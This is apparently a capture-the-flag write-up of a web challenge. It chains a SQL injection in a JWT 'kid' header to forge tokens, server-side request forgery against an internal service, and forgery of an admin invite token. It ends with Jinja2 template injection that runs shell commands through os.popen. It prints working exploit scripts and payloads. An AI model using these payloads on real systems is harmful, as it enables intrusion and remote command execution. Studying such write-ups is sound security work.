# BYPASS CTF 2026-27 Quals - [Web] Continuum

| Category | Points | Solved |
|---|---|---|
| Web | 250 | 2026-12-26 22:18 KST |

### Description

> Continuum keeps the lights on. Our incident console is where the on-call crew watches the upstreams and rides out the storms — operators get dashboards, and the people who actually keep Continuum *itself* running get rather more than that. That back office isn't something we advertise.
>
> We've locked it down the usual way. Find the seams, work your way inward, and prove you can reach the room where the real decisions happen.
>
> Not every door that opens is the one you want — the flag's at the end of the road, not the first thing that looks like one.

<br>

### Analysis

I signed up and logged in: the role is `viewer`, and the dashboard shows one API meant for operators.

![Dashboard as seen by a viewer](img/01.png)

I opened `/static/app.js`, and its comments still contain internal addresses and the token structure.

```js
// --- internal notes (ops) -------------------------------------------------
// Cache warmup pings the renderer worker directly during deploy:
//     GET http://orchestrator:9000/health
// Operator health-probe proxy:  POST /api/probe  {"url": "..."}
//   (runs a server-side GET against a monitored upstream and returns the body)
// Session tokens are HS256; the signing key is resolved by the token's `kid`.
```

Calling `/api/probe` as a viewer is blocked with `operator role required`.

It says the signing key is looked up by `kid`, so SQL Injection seemed possible.

I used `UNION` to make the signing key lookup return `k`, and made an operator token signed with the same `k`.

```python
b=lambda x: base64.urlsafe_b64encode(x).rstrip(b"=").decode()
KID="x' UNION SELECT 'k'-- -"
def tok(kid,key=b"k",role="operator"):
    s=b(json.dumps({"alg":"HS256","typ":"JWT","kid":kid}).encode())+"."
    s+=b(json.dumps({"email":"lane@example.com","role":role,"exp":int(time.time())+7200}).encode())
    return s+"."+b(hmac.new(key,s.encode(),hashlib.sha256).digest())
```

With this token I put `http://orchestrator:9000/` into `/api/probe`, and the internal service's response came back as is. Two values are redacted.

```json
{"debug_asset":"/assets/app.js.map",
 "instance_seed":"<omitted>",
 "legacy_flag":"BYPASS_CTF{0rch3str4t0r_d3c0y_n0t_th3_r34l_fl4g}",
 "note":"invite signing logic is in the debug asset. release channel is on the edge X-Release header.",
 "service":"continuum-orchestrator",
 "sign_key_part":"<omitted>"}
```

`legacy_flag` stands out, but it is a decoy that says `d3c0y` and `n0t_th3_r34l`.

In the same way I fetched `/assets/app.js.map`, and it describes how invites are signed.

```js
//   function deriveSecret(signKeyPart, releaseChannel, instanceSeed) {
//       return sha256(`${signKeyPart}:${releaseChannel}:${instanceSeed}`);  // hex
//   }
//
//   // invite payload is exactly: { email, role, scope, exp }
//   function buildInviteToken(payload) {
//       const canonical = canonicalJSON(payload);  // keys sorted, no whitespace
//       const secret    = deriveSecret(SIGN_KEY_PART, X_RELEASE, INSTANCE_SEED);
//       return base64url(canonical) + "." + hmacSHA256(canonical, secret);  // hex mac
//   }
//
// POST the resulting token to the edge as  /api/invite/accept  {"token": "..."}
// to upgrade a session to backoffice admin.
```

All three values that make up the signing key can be read, so I made an admin invite myself.

`go` is a function that sends a request and returns the status, body and headers, and `ck_of` takes only the session out of `Set-Cookie`.

```python
def admin():
    s,d,h=go("POST","/api/probe",{"url":"http://orchestrator:9000/"},ck=tok(KID))
    cfg=json.loads(json.loads(d)["body"])
    S=hashlib.sha256(f"{cfg['sign_key_part']}:{h['X-Release']}:{cfg['instance_seed']}".encode()).hexdigest()
    em="lane-"+secrets.token_hex(4)+"@example.com"
    p=json.dumps({"email":em,"role":"admin","scope":"backoffice","exp":int(time.time())+3000},
                 sort_keys=True,separators=(",",":"))
    s,d,h=go("POST","/api/invite/accept",{"token":b(p.encode())+"."
                 +hmac.new(S.encode(),p.encode(),hashlib.sha256).hexdigest()})
    return ck_of(h)
```

```text
{"message":"session upgraded to backoffice admin","status":"admin granted"}
```

<br>

### Rabbit Hole

I had an admin session, but nowhere to use it. Hm?

`/backoffice` and `/admin` are 404, and `/dashboard` is exactly the same as it was for viewer.

I read the responses again, but the next path was nowhere in them.

I combined words that looked like clues and checked 1,682 paths, but all of them were 404.

The organizers said not to brute force, so I stopped blindly trying paths.

I also made a few dozen at a time from words in the challenge description, but those were 404 too.

<br>

### Exploit

I found the last path by guessing. I never found a clue that gives its name.

I had asked an AI for advice and had 30 candidate names from it, and I checked them one by one.

A request with a nonexistent method, `ZZ`, gives 404 for a path that does not exist and 405 for one that does.

```text
ZZ /api/backoffice/report/preview    404
ZZ /api/report/preview               405    Allow: POST, OPTIONS
```

An admin token forged through `kid` is blocked with `backoffice admin only`, and only the session from the invite gets through.

I sent `hello {{7*7}}` under different field names, and only `template` gave back a calculated value.

```text
{"template": "hello {{7*7}}"}    {"rendered":"hello 49"}
{"content": "hello {{7*7}}"}     {"rendered":""}
```

It is Jinja2 SSTI. Running `ls` through `os.popen` showed `/flag.txt`, so I just read it.

```python
a=admin()
def t(x):
    r=go("POST","/api/report/preview",{"template":x},a); return html.unescape(json.loads(r[1])["rendered"])
print(t("{{cycler.__init__.__globals__.os.popen('id; pwd; ls -la . /; ls -la /app /flag* /home /root 2>&1').read()}}"))
print("FLAG.TXT:",repr(t("{{cycler.__init__.__globals__.os.popen('cat /flag.txt').read()}}")))
```

![The run that printed the flag](img/02.png)

I also read the server source: `kid` is concatenated straight into the SQL statement, and `template` goes straight into `render_template_string`.

```python
def lookup_secret(kid):
    # INTENTIONALLY VULNERABLE: kid is concatenated straight into SQL.
    c = db(); cur = c.cursor()
    q = "SELECT secret FROM signing_keys WHERE kid='%s'" % kid
    # ...

@app.post("/api/report/preview")
def report_preview():
    if not is_admin(current()):
        return jsonify(error="backoffice admin only"), 403
    d = request.get_json(force=True, silent=True) or request.form
    template = d.get("template") or ""
    try:
        out = render_template_string(template)
    # ...
```

flag is

***BYPASS_CTF{c0nt1nuum_14dd87f530c04a9c5110}***
